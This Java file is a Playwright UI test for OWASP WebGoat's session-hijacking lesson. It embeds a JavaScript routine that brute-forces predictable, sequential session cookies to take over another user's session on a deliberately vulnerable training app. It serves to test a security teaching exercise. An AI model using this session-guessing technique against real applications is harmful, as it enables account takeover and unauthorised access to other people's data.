/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;
import static org.assertj.core.api.Assertions.assertThat;

import com.microsoft.playwright.Browser;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;

class HijackSessionLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("HijackSession");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  /**
   * Looks for a skipped number between two session ids. That session belongs to another user and
   * was made right after the first one. Both loops have a fixed limit.
   */
  private static final String FIND_SESSION =
      """
      async () => {
        const path = '; path=/WebGoat' + (location.protocol === 'https:' ? '; secure' : '');
        const login = async () => (await fetch('HijackSession/login', {
          method: 'POST',
          body: new URLSearchParams({ username: 'user', password: 'password' }),
        })).json();
        const newSession = async () => {
          document.cookie = 'hijack_cookie=; max-age=0' + path;
          await login();
          return document.cookie.match(/hijack_cookie=(\\d+)-(\\d+)/).slice(1).map(BigInt);
        };
        let [id, time] = await newSession();
        for (let i = 0; i < 80; i++) {
          const [nextId, nextTime] = await newSession();
          if (nextId - id === 2n) {
            for (let t = time; t <= nextTime && t < time + 50n; t++) {
              const session = `${id + 1n}-${t}`;
              document.cookie = 'hijack_cookie=' + session + path;
              if ((await login()).lessonCompleted) return session;
            }
          }
          [id, time] = [nextId, nextTime];
          if (i % 10 === 9) [id, time] = await newSession();
        }
        return null;
      }
      """;

  @Test
  @DisplayName("a skipped session id gives access to the session of another user")
  void hijackSession() {
    lesson.goToPage(2);
    logIn();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(2);

    assertThat(lesson.getPage().evaluate(FIND_SESSION)).as("hijacked session").isNotNull();
    // The hijacked cookie is still set, the form now uses it.
    logIn();

    lesson.assertSolved(2);
  }

  private void logIn() {
    lesson.field("username").fill("user");
    lesson.field("password").fill("password");
    lesson.button("Access").click();
  }
}
